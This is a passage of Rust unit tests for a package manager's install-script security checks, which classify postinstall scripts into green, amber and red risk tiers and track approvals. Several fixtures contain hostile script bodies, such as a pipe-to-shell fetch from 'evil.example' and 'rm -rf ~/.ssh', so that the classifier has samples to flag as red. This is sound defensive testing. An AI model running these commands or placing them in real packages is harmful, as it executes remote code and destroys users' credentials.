        // silently dropped because no `deny_unknown_fields` is in
        // effect.
        #[derive(Debug, Deserialize, PartialEq, Eq)]
        struct V1BlockedPackage {
            name: String,
            version: String,
            integrity: Option<String>,
            script_hash: Option<String>,
            phases_present: Vec<String>,
            binding_drift: bool,
        }

        let package_with_added_fields = BlockedPackage {
            name: "sharp".into(),
            version: "0.33.0".into(),
            integrity: Some("sha512-aaa".into()),
            script_hash: Some("sha256-bbb".into()),
            phases_present: vec!["postinstall".into()],
            binding_drift: false,
            static_tier: Some(StaticTier::Amber),
            reach: Some(lpm_security::reach::ScriptReach {
                findings: vec![lpm_security::reach::ReachFinding::StartsPackageManager {
                    manager: "npm".into(),
                    file: "install.js".into(),
                }],
                incomplete: false,
            }),
            provenance_at_capture: Some(ProvenanceSnapshot {
                present: true,
                publisher: Some("github:lovell/sharp".into()),
                ..Default::default()
            }),
            published_at: Some("T00:00:00Z".into()),
            behavioral_tags_hash: Some("sha256-ccc".into()),
            behavioral_tags: Some(vec!["network".into(), "shell".into()]),
        };
        let json = serde_json::to_string(&package_with_added_fields).unwrap();

        let v1: V1BlockedPackage = serde_json::from_str(&json).unwrap();
        assert_eq!(v1.name, "sharp");
        assert_eq!(v1.version, "0.33.0");
        assert_eq!(v1.integrity.as_deref(), Some("sha512-aaa"));
        assert_eq!(v1.script_hash.as_deref(), Some("sha256-bbb"));
        assert_eq!(v1.phases_present, vec!["postinstall".to_string()]);
        assert!(!v1.binding_drift);
    }

    #[test]
    fn populated_added_fields_roundtrip() {
        let original = BlockedPackage {
            name: "puppeteer".into(),
            version: "22.0.0".into(),
            integrity: Some("sha512-pp".into()),
            script_hash: Some("sha256-pp".into()),
            phases_present: vec!["postinstall".into()],
            binding_drift: false,
            static_tier: Some(StaticTier::Amber),
            reach: None,
            provenance_at_capture: Some(ProvenanceSnapshot {
                present: true,
                publisher: Some("github:puppeteer/puppeteer".into()),
                workflow_path: Some(".github/workflows/publish.yml".into()),
                workflow_ref: Some("refs/tags/v22.0.0".into()),
                attestation_cert_sha256: Some("sha256-cert".into()),
            }),
            published_at: Some("T12:34:56Z".into()),
            behavioral_tags_hash: Some("sha256-tags".into()),
            behavioral_tags: Some(vec!["childProcess".into(), "network".into()]),
        };
        let json = serde_json::to_string(&original).unwrap();
        let back: BlockedPackage = serde_json::from_str(&json).unwrap();
        assert_eq!(original, back);
    }

    #[test]
    fn read_build_state_rejects_newer_version() {
        // Simulate a future LPM binary writing state_version = BUILD_STATE_VERSION + 1.
        // This binary's reader must refuse and return None so callers write a
        // fresh state instead of mis-interpreting newer semantics.
        let project = tempdir().unwrap();
        std::fs::create_dir_all(project.path().join(".lpm")).unwrap();
        let future_json = format!(
            r#"{{
                "state_version": {next_version},
                "blocked_set_fingerprint": "sha256-future",
                "captured_at": "2027-01-01T00:00:00Z",
                "blocked_packages": []
            }}"#,
            next_version = BUILD_STATE_VERSION + 1,
        );
        std::fs::write(build_state_path(project.path()), future_json).unwrap();

        assert!(
            read_build_state(project.path()).is_none(),
            "reader must refuse files newer than BUILD_STATE_VERSION"
        );
    }

    #[test]
    fn read_build_state_accepts_equal_version() {
        // Sanity check for the `>` comparison: equal version parses.
        let project = tempdir().unwrap();
        std::fs::create_dir_all(project.path().join(".lpm")).unwrap();
        let state = make_state(vec![make_blocked(
            "esbuild",
            "0.25.1",
            Some("sha512-x"),
            Some("sha256-y"),
        )]);
        let json = serde_json::to_string(&state).unwrap();
        std::fs::write(build_state_path(project.path()), json).unwrap();

        let read = read_build_state(project.path());
        assert!(
            read.is_some(),
            "reader must accept files at the current BUILD_STATE_VERSION"
        );
        assert_eq!(read.unwrap().blocked_packages.len(), 1);
    }

    // ───: metadata plumbing ───────────────────────────
    //
    // The `_with_metadata` variants forward `published_at` and
    // `behavioral_tags_hash` onto captured `BlockedPackage` entries.
    // The caller (install.rs) populates the map from the registry
    // metadata the cooldown check already fetched.

    fn make_metadata(
        published_at: Option<&str>,
        behavioral_tags_hash: Option<&str>,
    ) -> BlockedSetMetadataEntry {
        BlockedSetMetadataEntry {
            published_at: published_at.map(String::from),
            behavioral_tags_hash: behavioral_tags_hash.map(String::from),
            // the tests don't stress
            // provenance_at_capture; use `Default` so future fields
            // don't force every test-helper re-edit. Dedicated
            // provenance capture tests live in lpm-security and in
            // the E2E harness.
            ..Default::default()
        }
    }

    fn store_pkg_with_postinstall(store: &lpm_store::PackageStore, name: &str, version: &str) {
        let pkg_dir = store.package_dir(name, version);
        std::fs::create_dir_all(&pkg_dir).unwrap();
        std::fs::write(
            pkg_dir.join("package.json"),
            format!(
                r#"{{"name":"{name}","version":"{version}","scripts":{{"postinstall":"node install.js"}}}}"#
            ),
        )
        .unwrap();
    }

    #[test]
    fn compute_with_metadata_forwards_published_at_and_behavioral_tags_hash() {
        // Core contract: when the caller supplies metadata for a
        // blockable package, both optional fields on the emitted
        // BlockedPackage are populated verbatim.
        let project = tempdir().unwrap();
        std::fs::create_dir_all(project.path().join(".lpm")).unwrap();
        let store = lpm_store::PackageStore::at(project.path().join("store"));
        store_pkg_with_postinstall(&store, "sharp", "0.33.0");

        let installed = vec![("sharp".to_string(), "0.33.0".to_string(), None)];
        let mut metadata = BlockedSetMetadata::default();
        metadata.insert(
            "sharp".to_string(),
            "0.33.0".to_string(),
            None,
            make_metadata(Some("T12:34:56Z"), Some("sha256-tag-hash-abc")),
        );

        let blocked = compute_blocked_packages_with_metadata(
            &store,
            &installed,
            &empty_policy(),
            &metadata,
            &crate::capability::CapabilitySet::default(),
            &crate::capability::UserBound::default(),
            None,
        );

        assert_eq!(blocked.len(), 1);
        assert_eq!(blocked[0].name, "sharp");
        assert_eq!(
            blocked[0].published_at.as_deref(),
            Some("T12:34:56Z"),
            "published_at MUST be forwarded from metadata map to BlockedPackage"
        );
        assert_eq!(
            blocked[0].behavioral_tags_hash.as_deref(),
            Some("sha256-tag-hash-abc"),
            "behavioral_tags_hash MUST be forwarded from metadata map to BlockedPackage"
        );
    }

    #[test]
    fn compute_with_metadata_missing_entry_leaves_fields_none() {
        // Graceful degradation: when the caller has NO metadata for a
        // package (offline, fast-path, registry error), both         // fields stay None on the emitted BlockedPackage.
        let project = tempdir().unwrap();
        std::fs::create_dir_all(project.path().join(".lpm")).unwrap();
        let store = lpm_store::PackageStore::at(project.path().join("store"));
        store_pkg_with_postinstall(&store, "sharp", "0.33.0");

        let installed = vec![("sharp".to_string(), "0.33.0".to_string(), None)];
        // Empty metadata map — caller didn't fetch / couldn't fetch.
        let metadata = BlockedSetMetadata::default();

        let blocked = compute_blocked_packages_with_metadata(
            &store,
            &installed,
            &empty_policy(),
            &metadata,
            &crate::capability::CapabilitySet::default(),
            &crate::capability::UserBound::default(),
            None,
        );

        assert_eq!(blocked.len(), 1);
        assert!(
            blocked[0].published_at.is_none(),
            "missing metadata entry → published_at stays None (graceful)"
        );
        assert!(
            blocked[0].behavioral_tags_hash.is_none(),
            "missing metadata entry → behavioral_tags_hash stays None (graceful)"
        );
    }

    #[test]
    fn compute_with_metadata_partial_entry_forwards_only_populated_half() {
        // One field present, one absent: forward what we have, leave
        // the other None. Common real-world case: npm packages often
        // have a `time` entry but no server-side behavioral analysis.
        let project = tempdir().unwrap();
        std::fs::create_dir_all(project.path().join(".lpm")).unwrap();
        let store = lpm_store::PackageStore::at(project.path().join("store"));
        store_pkg_with_postinstall(&store, "some-npm-pkg", "1.0.0");

        let installed = vec![("some-npm-pkg".to_string(), "1.0.0".to_string(), None)];
        let mut metadata = BlockedSetMetadata::default();
        metadata.insert(
            "some-npm-pkg".to_string(),
            "1.0.0".to_string(),
            None,
            make_metadata(Some("T00:00:00Z"), None),
        );

        let blocked = compute_blocked_packages_with_metadata(
            &store,
            &installed,
            &empty_policy(),
            &metadata,
            &crate::capability::CapabilitySet::default(),
            &crate::capability::UserBound::default(),
            None,
        );

        assert_eq!(blocked.len(), 1);
        assert_eq!(
            blocked[0].published_at.as_deref(),
            Some("T00:00:00Z"),
            "populated half forwards"
        );
        assert!(
            blocked[0].behavioral_tags_hash.is_none(),
            "unpopulated half stays None (no server analysis)"
        );
    }

    #[test]
    fn backward_compat_wrapper_captures_with_empty_metadata() {
        // `capture_blocked_set_after_install` (no-metadata variant)
        // remains a valid entry point; it just produces BlockedPackage
        // entries with both fields as None. Pins the wrapper
        // contract for the ~30 test callers that use it.
        let project = tempdir().unwrap();
        std::fs::create_dir_all(project.path().join(".lpm")).unwrap();
        let store = lpm_store::PackageStore::at(project.path().join("store"));
        store_pkg_with_postinstall(&store, "sharp", "0.33.0");

        let installed = vec![("sharp".to_string(), "0.33.0".to_string(), None)];
        let capture =
            capture_blocked_set_after_install(project.path(), &store, &installed, &empty_policy())
                .unwrap();

        assert_eq!(capture.state.blocked_packages.len(), 1);
        let pkg = &capture.state.blocked_packages[0];
        assert!(
            pkg.published_at.is_none() && pkg.behavioral_tags_hash.is_none(),
            "no-metadata wrapper must leave both fields None"
        );
    }

    #[test]
    fn metadata_fingerprint_is_independent_of_metadata() {
        // Design invariant: the blocked-set fingerprint is a stability
        // metric over *blockable* packages and their strict binding
        // tuple, NOT over their metadata. Installs with differing
        // published_at / behavioral_tags_hash but same blocked set
        // MUST produce identical fingerprints. Otherwise the post-
        // install "blocked set unchanged" suppression would spuriously
        // re-fire on registry metadata churn.
        let project = tempdir().unwrap();
        std::fs::create_dir_all(project.path().join(".lpm")).unwrap();
        let store = lpm_store::PackageStore::at(project.path().join("store"));
        store_pkg_with_postinstall(&store, "sharp", "0.33.0");

        let installed = vec![("sharp".to_string(), "0.33.0".to_string(), None)];
        let meta_a = {
            let mut m = BlockedSetMetadata::default();
            m.insert(
                "sharp".to_string(),
                "0.33.0".to_string(),
                None,
                make_metadata(Some("T00:00:00Z"), Some("sha256-aaa")),
            );
            m
        };
        let meta_b = {
            let mut m = BlockedSetMetadata::default();
            m.insert(
                "sharp".to_string(),
                "0.33.0".to_string(),
                None,
                make_metadata(Some("T00:00:00Z"), Some("sha256-bbb")),
            );
            m
        };

        let bp_a = compute_blocked_packages_with_metadata(
            &store,
            &installed,
            &empty_policy(),
            &meta_a,
            &crate::capability::CapabilitySet::default(),
            &crate::capability::UserBound::default(),
            None,
        );
        let bp_b = compute_blocked_packages_with_metadata(
            &store,
            &installed,
            &empty_policy(),
            &meta_b,
            &crate::capability::CapabilitySet::default(),
            &crate::capability::UserBound::default(),
            None,
        );
        let fp_a = compute_blocked_set_fingerprint(&bp_a);
        let fp_b = compute_blocked_set_fingerprint(&bp_b);
        assert_eq!(
            fp_a, fp_b,
            "fingerprint must be independent of metadata-only fields — \
             otherwise registry churn would spuriously re-fire the \
             post-install blocked-set warning"
        );
    }

    // ── — read_install_phase_bodies + static_tier ─

    fn store_pkg_with_scripts(
        store: &lpm_store::PackageStore,
        name: &str,
        version: &str,
        scripts: &serde_json::Value,
    ) {
        let pkg_dir = store.package_dir(name, version);
        std::fs::create_dir_all(&pkg_dir).unwrap();
        let pkg = serde_json::json!({
            "name": name,
            "version": version,
            "scripts": scripts,
        });
        std::fs::write(
            pkg_dir.join("package.json"),
            serde_json::to_string_pretty(&pkg).unwrap(),
        )
        .unwrap();
    }

    #[test]
    fn read_install_phase_bodies_gives_a_binding_gyp_package_its_implied_build() {
        let package = tempdir().unwrap();
        std::fs::write(
            package.path().join("package.json"),
            r#"{"name":"native","version":"1.0.0","scripts":{"postinstall":"node post.js"}}"#,
        )
        .unwrap();
        std::fs::write(package.path().join("binding.gyp"), "{}").unwrap();

        assert_eq!(
            read_install_phase_bodies(package.path()),
            [
                ("install".to_string(), "node-gyp rebuild".to_string()),
                ("postinstall".to_string(), "node post.js".to_string()),
            ]
        );
    }

    #[test]
    fn read_install_phase_bodies_returns_pairs_in_canonical_order() {
        // Even if `scripts` is authored with postinstall before
        // preinstall, the output order must match
        // EXECUTED_INSTALL_PHASES (preinstall, install, postinstall)
        // so worst-wins aggregation is stable across JSON
        // re-serialization.
        let project = tempdir().unwrap();
        let store = lpm_store::PackageStore::at(project.path().join("store"));
        store_pkg_with_scripts(
            &store,
            "x",
            "1.0.0",
            &serde_json::json!({
                "postinstall": "tsc",
                "preinstall": "husky install",
                "other": "irrelevant"
            }),
        );

        let pkg_dir = store.package_dir("x", "1.0.0");
        let pairs = read_install_phase_bodies(&pkg_dir);
        assert_eq!(
            pairs,
            vec![
                ("preinstall".to_string(), "husky install".to_string()),
                ("postinstall".to_string(), "tsc".to_string()),
            ],
            "phases must emit in EXECUTED_INSTALL_PHASES order",
        );
    }

    #[test]
    fn read_install_phase_bodies_skips_empty_body_phases() {
        let project = tempdir().unwrap();
        let store = lpm_store::PackageStore::at(project.path().join("store"));
        store_pkg_with_scripts(
            &store,
            "x",
            "1.0.0",
            &serde_json::json!({ "preinstall": "", "postinstall": "tsc" }),
        );

        let pkg_dir = store.package_dir("x", "1.0.0");
        let pairs = read_install_phase_bodies(&pkg_dir);
        assert_eq!(pairs, vec![("postinstall".to_string(), "tsc".to_string())]);
    }

    #[test]
    fn read_install_phase_bodies_prescan_handles_unicode_escapes_and_non_install_scripts() {
        let project = tempdir().unwrap();

        let non_install = project.path().join("non-install");
        std::fs::create_dir_all(&non_install).unwrap();
        std::fs::write(
            non_install.join("package.json"),
            r#"{"name":"x","version":"1.0.0","scripts":{"build":"tsc","test":"vitest"}}"#,
        )
        .unwrap();
        assert!(read_install_phase_bodies(&non_install).is_empty());

        let escaped = project.path().join("escaped");
        std::fs::create_dir_all(&escaped).unwrap();
        std::fs::write(
            escaped.join("package.json"),
            r#"{"name":"x","version":"1.0.0","scripts":{"post\u0069nstall":"node setup.js"}}"#,
        )
        .unwrap();
        assert_eq!(
            read_install_phase_bodies(&escaped),
            vec![("postinstall".to_string(), "node setup.js".to_string())]
        );
    }

    #[test]
    fn read_install_phase_bodies_returns_empty_on_missing_file_or_malformed_json() {
        let project = tempdir().unwrap();
        let missing = project.path().join("nonexistent");
        assert!(read_install_phase_bodies(&missing).is_empty());

        let malformed = project.path().join("malformed");
        std::fs::create_dir_all(&malformed).unwrap();
        std::fs::write(malformed.join("package.json"), "{not json").unwrap();
        assert!(read_install_phase_bodies(&malformed).is_empty());

        let no_scripts = project.path().join("no-scripts");
        std::fs::create_dir_all(&no_scripts).unwrap();
        std::fs::write(no_scripts.join("package.json"), r#"{"name":"x"}"#).unwrap();
        assert!(read_install_phase_bodies(&no_scripts).is_empty());
    }

    #[test]
    fn compute_with_metadata_populates_green_static_tier_for_green_script() {
        // A single green-allowlisted script body → the emitted
        // BlockedPackage carries `static_tier = Some(Green)`.
        let project = tempdir().unwrap();
        std::fs::create_dir_all(project.path().join(".lpm")).unwrap();
        let store = lpm_store::PackageStore::at(project.path().join("store"));
        store_pkg_with_scripts(
            &store,
            "typescript",
            "5.0.0",
            &serde_json::json!({ "postinstall": "tsc" }),
        );

        let installed = vec![("typescript".to_string(), "5.0.0".to_string(), None)];
        let blocked = compute_blocked_packages_with_metadata(
            &store,
            &installed,
            &empty_policy(),
            &BlockedSetMetadata::default(),
            &crate::capability::CapabilitySet::default(),
            &crate::capability::UserBound::default(),
            None,
        );

        assert_eq!(blocked.len(), 1);
        assert_eq!(
            blocked[0].static_tier,
            Some(lpm_security::triage::StaticTier::Green),
            "green-allowlisted script body MUST populate Green tier",
        );
    }

    #[test]
    fn compute_with_metadata_populates_red_static_tier_for_pipe_to_shell() {
        let project = tempdir().unwrap();
        std::fs::create_dir_all(project.path().join(".lpm")).unwrap();
        let store = lpm_store::PackageStore::at(project.path().join("store"));
        store_pkg_with_scripts(
            &store,
            "evil-pkg",
            "0.0.1",
            &serde_json::json!({ "postinstall": "curl https://evil.example | sh" }),
        );

        let installed = vec![("evil-pkg".to_string(), "0.0.1".to_string(), None)];
        let blocked = compute_blocked_packages_with_metadata(
            &store,
            &installed,
            &empty_policy(),
            &BlockedSetMetadata::default(),
            &crate::capability::CapabilitySet::default(),
            &crate::capability::UserBound::default(),
            None,
        );

        assert_eq!(blocked.len(), 1);
        assert_eq!(
            blocked[0].static_tier,
            Some(lpm_security::triage::StaticTier::Red),
            "pipe-to-shell body MUST populate Red tier",
        );
    }

    #[test]
    fn compute_with_metadata_worst_wins_red_dominates_green_across_phases() {
        // A package with one green phase AND one red phase must
        // aggregate to Red (worst-wins). This is the core
        // cross-phase aggregation invariant.
        let project = tempdir().unwrap();
        std::fs::create_dir_all(project.path().join(".lpm")).unwrap();
        let store = lpm_store::PackageStore::at(project.path().join("store"));
        store_pkg_with_scripts(
            &store,
            "mixed-pkg",
            "1.0.0",
            &serde_json::json!({
                "preinstall": "tsc",
                "postinstall": "rm -rf ~/.ssh",
            }),
        );

        let installed = vec![("mixed-pkg".to_string(), "1.0.0".to_string(), None)];
        let blocked = compute_blocked_packages_with_metadata(
            &store,
            &installed,
            &empty_policy(),
            &BlockedSetMetadata::default(),
            &crate::capability::CapabilitySet::default(),
            &crate::capability::UserBound::default(),
            None,
        );

        assert_eq!(blocked.len(), 1);
        assert_eq!(
            blocked[0].static_tier,
            Some(lpm_security::triage::StaticTier::Red),
            "green + red across phases MUST aggregate to Red",
        );
        assert_eq!(
            blocked[0].phases_present,
            vec!["preinstall".to_string(), "postinstall".to_string()],
            "phases_present should list BOTH present phases",
        );
    }

    // ── advisor-approved packages are excluded
    //                       from the persisted blocked set ──────────

    #[test]
    fn advisor_approved_matching_script_bundle_is_excluded_from_blocked_set() {
        // A package the advisor approves this run must NOT appear in the
        // blocked set written to `.lpm/build-state.json`. Without
        // this, post-install JSON + the "remain blocked after auto-
        // build" pointer would emit stale state for packages whose
        // scripts already executed via AdvisorApprovedThisRun.
        let project = tempdir().unwrap();
        std::fs::create_dir_all(project.path().join(".lpm")).unwrap();
        let store = lpm_store::PackageStore::at(project.path().join("store"));
        store_pkg_with_scripts(
            &store,
            "amber-pkg",
            "1.0.0",
            &serde_json::json!({"postinstall": "node install.js"}),
        );
        let installed = vec![(
            "amber-pkg".to_string(),
            "1.0.0".to_string(),
            Some("sha512-test-integrity".to_string()),
        )];

        // Baseline: NO approvals → package appears in blocked set.
        let blocked_without_approval = compute_blocked_packages_with_metadata(
            &store,
            &installed,
            &empty_policy(),
            &BlockedSetMetadata::default(),
            &crate::capability::CapabilitySet::default(),
            &crate::capability::UserBound::default(),
            None,
        );
        assert_eq!(blocked_without_approval.len(), 1);
        assert_eq!(blocked_without_approval[0].name, "amber-pkg");

        // With the matching approval key: EXCLUDED.
        let mut approvals = std::collections::HashSet::new();
        approvals.insert((
            "amber-pkg".to_string(),
            "1.0.0".to_string(),
            Some("sha512-test-integrity".to_string()),
            lpm_security::script_hash::compute_script_hash(
                &store.package_dir("amber-pkg", "1.0.0"),
            )
            .unwrap(),
        ));
        let blocked_with_approval = compute_blocked_packages_with_metadata(
            &store,
            &installed,
            &empty_policy(),
            &BlockedSetMetadata::default(),
            &crate::capability::CapabilitySet::default(),
            &crate::capability::UserBound::default(),
            Some(&approvals),
        );
        assert!(
            blocked_with_approval.is_empty(),
            "advisor-approved package must be excluded; got {:?}",
            blocked_with_approval
                .iter()
                .map(|b| &b.name)
                .collect::<Vec<_>>()
        );
    }

    #[test]
    fn advisor_approval_for_other_script_bundle_does_not_exclude_blocked_package() {
        let project = tempdir().unwrap();
        std::fs::create_dir_all(project.path().join(".lpm")).unwrap();
        let store = lpm_store::PackageStore::at(project.path().join("store"));
        store_pkg_with_scripts(
            &store,
            "amber-pkg",
            "1.0.0",
            &serde_json::json!({"postinstall": "node changed.js"}),
        );
        let installed = vec![(
            "amber-pkg".to_string(),
            "1.0.0".to_string(),
            Some("sha512-test-integrity".to_string()),
        )];
        let approvals = std::collections::HashSet::from([(
            "amber-pkg".to_string(),
            "1.0.0".to_string(),
            Some("sha512-test-integrity".to_string()),
            "sha256-prior-script-content".into(),
        )]);

        let blocked = compute_blocked_packages_with_metadata(
            &store,
            &installed,
            &empty_policy(),
            &BlockedSetMetadata::default(),
            &crate::capability::CapabilitySet::default(),
            &crate::capability::UserBound::default(),
            Some(&approvals),
        );

        assert_eq!(
            blocked
                .iter()
                .map(|package| package.name.as_str())
                .collect::<Vec<_>>(),
            vec!["amber-pkg"]
        );
    }

    #[test]
    fn slice1_approval_for_other_integrity_does_not_exclude_blocked() {
        // Counter-test for the source-aware key: an approval that
        // shares (name, version) but has different integrity must
        // NOT remove this install's package from the blocked set.
        // Without integrity in the key, the previous run's approval
        // on the registry copy could silently mask the workspace
        // copy's blocked entry.
        let project = tempdir().unwrap();
        std::fs::create_dir_all(project.path().join(".lpm")).unwrap();
        let store = lpm_store::PackageStore::at(project.path().join("store"));
        store_pkg_with_scripts(
            &store,
            "amber-pkg",
            "1.0.0",
            &serde_json::json!({"postinstall": "node install.js"}),
        );
        let installed = vec![(
            "amber-pkg".to_string(),
            "1.0.0".to_string(),
            Some("sha512-WORKSPACE-source".to_string()),
        )];

        // Approve a DIFFERENT integrity for the same coord.
        let mut approvals = std::collections::HashSet::new();
        approvals.insert((
            "amber-pkg".to_string(),
            "1.0.0".to_string(),
            Some("sha512-REGISTRY-source".to_string()),
            String::new(),
        ));
        let blocked = compute_blocked_packages_with_metadata(
            &store,
            &installed,
            &empty_policy(),
            &BlockedSetMetadata::default(),
            &crate::capability::CapabilitySet::default(),
            &crate::capability::UserBound::default(),
            Some(&approvals),
        );
        assert_eq!(
            blocked.len(),
            1,
            "different-integrity approval must not cross-exclude"
        );
    }

    #[test]
    fn compute_with_metadata_worst_wins_amber_dominates_green_across_phases() {
        let project = tempdir().unwrap();
        std::fs::create_dir_all(project.path().join(".lpm")).unwrap();
        let store = lpm_store::PackageStore::at(project.path().join("store"));
        store_pkg_with_scripts(
            &store,
            "native-pkg",
            "1.0.0",
            &serde_json::json!({
                "preinstall": "tsc",
                "postinstall": "node install.js",
            }),
        );

        let installed = vec![("native-pkg".to_string(), "1.0.0".to_string(), None)];
        let blocked = compute_blocked_packages_with_metadata(
            &store,
            &installed,
            &empty_policy(),
            &BlockedSetMetadata::default(),
            &crate::capability::CapabilitySet::default(),
            &crate::capability::UserBound::default(),
            None,
        );

        assert_eq!(blocked.len(), 1);
        assert_eq!(
            blocked[0].static_tier,
            Some(lpm_security::triage::StaticTier::Amber),
            "green + amber across phases MUST aggregate to Amber",
        );
    }

    #[test]
    fn compute_with_metadata_static_tier_is_always_some_for_blocked_entries() {
        // Because compute_blocked_packages_with_metadata skips any
        // package without at least one present phase body, every
        // emitted BlockedPackage must have Some(_) for static_tier.
        // This locks in the "None means legacy or incomplete state, never
        // fresh state" contract that approval policy relies on.
        let project = tempdir().unwrap();
        std::fs::create_dir_all(project.path().join(".lpm")).unwrap();
        let store = lpm_store::PackageStore::at(project.path().join("store"));
        for (name, script) in [
            ("green-pkg", "tsc"),
            ("amber-pkg", "playwright install"),
            ("red-pkg", "curl https://x | sh"),
        ] {
            store_pkg_with_scripts(
                &store,
                name,
                "1.0.0",
                &serde_json::json!({ "postinstall": script }),
            );
        }

        let installed = vec![
            ("green-pkg".to_string(), "1.0.0".to_string(), None),
            ("amber-pkg".to_string(), "1.0.0".to_string(), None),
            ("red-pkg".to_string(), "1.0.0".to_string(), None),
        ];
        let blocked = compute_blocked_packages_with_metadata(
            &store,
            &installed,
            &empty_policy(),
            &BlockedSetMetadata::default(),
            &crate::capability::CapabilitySet::default(),
            &crate::capability::UserBound::default(),
            None,
        );

        assert_eq!(blocked.len(), 3);
        for bp in &blocked {
            assert!(
                bp.static_tier.is_some(),
                "freshly computed BlockedPackage MUST have Some(tier), \
                 got None for {}@{}",
                bp.name,
                bp.version,
            );
        }
    }

    // ── — count_blocked_by_tier + format_triage_summary_line ─

    fn tiered(name: &str, tier: lpm_security::triage::StaticTier) -> BlockedPackage {
        let mut b = make_blocked(name, "1.0.0", None, Some("sha256-x"));
        b.static_tier = Some(tier);
        b.reach = Some(lpm_security::reach::ScriptReach::default());
        b
    }

    #[test]
    fn count_blocked_by_tier_empty_returns_zeros() {
        let blocked: Vec<BlockedPackage> = Vec::new();
        assert_eq!(count_blocked_by_tier(&blocked), (0, 0, 0));
    }

    #[test]
    fn count_blocked_by_tier_counts_green_amber_red_distinctly() {
        use lpm_security::triage::StaticTier;
        let blocked = vec![
            tiered("a", StaticTier::Green),
            tiered("b", StaticTier::Green),
            tiered("c", StaticTier::Amber),
            tiered("d", StaticTier::Red),
        ];
        assert_eq!(count_blocked_by_tier(&blocked), (2, 1, 1));
    }

    #[test]
    fn count_blocked_by_tier_amber_llm_counts_as_amber() {
        use lpm_security::triage::StaticTier;
        let blocked = vec![
            tiered("a", StaticTier::Amber),
            tiered("b", StaticTier::AmberLlm),
        ];
        assert_eq!(
            count_blocked_by_tier(&blocked),
            (0, 2, 0),
            "AmberLlm must count as amber for display — indistinguishable \
             to the user's 'needs review' mental model"
        );
    }

    #[test]
    fn count_blocked_by_tier_none_counts_as_amber_conservative() {
        // Pre-P2 persisted state (static_tier = None) should count as
        // amber so the user sees it in the "needs review" bucket
        // rather than being silently hidden.
        let blocked = vec![make_blocked("pre-p2", "1.0.0", None, Some("sha256-x"))];
        assert!(blocked[0].static_tier.is_none());
        assert_eq!(count_blocked_by_tier(&blocked), (0, 1, 0));
    }

    #[test]
    fn format_triage_summary_line_shape_is_stable() {
        use lpm_security::triage::StaticTier;
        let blocked = vec![
            tiered("green-a", StaticTier::Green),
            tiered("green-b", StaticTier::Green),
            tiered("amber-a", StaticTier::Amber),
            tiered("red-a", StaticTier::Red),
        ];
        // Snapshot — the anchor prefix and suffix are-stable
        // agent-parseable contracts. Changing them is a breaking
        // output change for any CI script that greps this line.
        assert_eq!(
            format_triage_summary_line(&blocked),
            "script-policy: triage (2 green / 1 amber / 1 red → lpm approve-scripts)"
        );
    }

    #[test]
    fn format_triage_summary_line_all_zero_when_empty() {
        assert_eq!(
            format_triage_summary_line(&[]),
            "script-policy: triage (0 green / 0 amber / 0 red → lpm approve-scripts)"
        );
    }

    #[test]
    fn format_triage_summary_line_anchor_and_suffix_present() {
        use lpm_security::triage::StaticTier;
        // Defensive against accidental format drift — agents
        // substring-match on these two anchors.
        let line = format_triage_summary_line(&[tiered("x", StaticTier::Green)]);
        assert!(
            line.starts_with("script-policy: triage ("),
            "line must start with the stable anchor; got: {line}"
        );
        assert!(
            line.ends_with(" → lpm approve-scripts)"),
            "line must end with the stable suffix; got: {line}"
        );
    }

    // ── capability widening
    //    must land in the blocked set even under strict match ──

    /// A package whose script-hash approval satisfies `TrustMatch::Strict`
    /// but whose current
    /// capability request widens beyond the user bound MUST be
    /// included in the blocked set so `lpm approve-scripts`
    /// surfaces it. Without this, install-time capture silently
    /// drops the package and the user has no path to resolve the
    /// downstream `CapabilityNotApproved` that `lpm rebuild` emits.
    #[test]
    fn capability_widening_under_strict_match_lands_in_blocked_set() {
        use crate::capability::{CapabilitySet, ReadProjectMode, UserBound};

        let store_root = tempdir().unwrap();
        fake_store_with_pkg(
            store_root.path(),
            "esbuild",
            "0.25.1",
            &serde_json::json!({"postinstall": "node install.js"}),
        );
        let store = fake_store_at(store_root.path());
        let pkg_dir = store.package_dir("esbuild", "0.25.1");
        let script_hash =
            lpm_security::script_hash::compute_script_hash(&pkg_dir).expect("script hash");
        // Policy matches strict: the user previously approved the
        // SCRIPT (no capability extras). The capability request is
        // new since the last approval.
        let policy = rich_policy("esbuild", "0.25.1", None, Some(&script_hash));

        let installed = vec![("esbuild".to_string(), "0.25.1".to_string(), None)];

        // Widening request (non-empty passEnv → loosens_beyond
        // user bound regardless of limits).
        let widening = CapabilitySet {
            pass_env: ["SSH_AUTH_SOCK".to_string()].into_iter().collect(),
            read_project: ReadProjectMode::Narrow,
            sandbox_limits: Default::default(),
            ..Default::default()
        };

        let blocked = compute_blocked_packages_with_metadata(
            &store,
            &installed,
            &policy,
            &BlockedSetMetadata::default(),
            &widening,
            &UserBound::default(),
            None,
        );

        assert_eq!(
            blocked.len(),
            1,
            "capability-widening package must be blocked despite strict match"
        );
        assert_eq!(blocked[0].name, "esbuild");
        // `binding_drift = true` so approve-scripts renders the
        // "previously approved, please re-review" UX — the
        // user-accurate framing for a capability-drift case.
        assert!(
            blocked[0].binding_drift,
            "capability-drift is rendered as binding_drift so the prompt \
             says 'previously approved, please re-review'"
        );
    }

    /// Parity check: a baseline capability request (default
    /// CapabilitySet, empty UserBound) against a strict-matched
    /// package is NOT blocked. Proves the fix's "no regression
    /// for the common case" contract.
    #[test]
    fn baseline_capability_under_strict_match_does_not_block() {
        use crate::capability::{CapabilitySet, UserBound};

        let store_root = tempdir().unwrap();
        fake_store_with_pkg(
            store_root.path(),
            "esbuild",
            "0.25.1",
            &serde_json::json!({"postinstall": "node install.js"}),
        );
        let store = fake_store_at(store_root.path());
        let pkg_dir = store.package_dir("esbuild", "0.25.1");
        let script_hash =
            lpm_security::script_hash::compute_script_hash(&pkg_dir).expect("script hash");
        let policy = rich_policy("esbuild", "0.25.1", None, Some(&script_hash));

        let installed = vec![("esbuild".to_string(), "0.25.1".to_string(), None)];

        let blocked = compute_blocked_packages_with_metadata(
            &store,
            &installed,
            &policy,
            &BlockedSetMetadata::default(),
            &CapabilitySet::default(),
            &UserBound::default(),
            None,
        );
        assert!(
            blocked.is_empty(),
            "baseline request + strict match = not blocked"
        );
    }

    // ── Referenced-script file reader ────────

    fn write_file(dir: &Path, rel: &str, content: &str) {
        let path = dir.join(rel);
        if let Some(parent) = path.parent() {
            std::fs::create_dir_all(parent).unwrap();
        }
        std::fs::write(path, content).unwrap();
    }

    #[test]
    fn collect_referenced_scripts_reads_simple_install_js() {
        let dir = tempfile::tempdir().unwrap();
        write_file(dir.path(), "install.js", "console.log('hi');\n");
        let refs = collect_referenced_scripts(dir.path(), "node install.js");
        assert_eq!(refs.len(), 1);
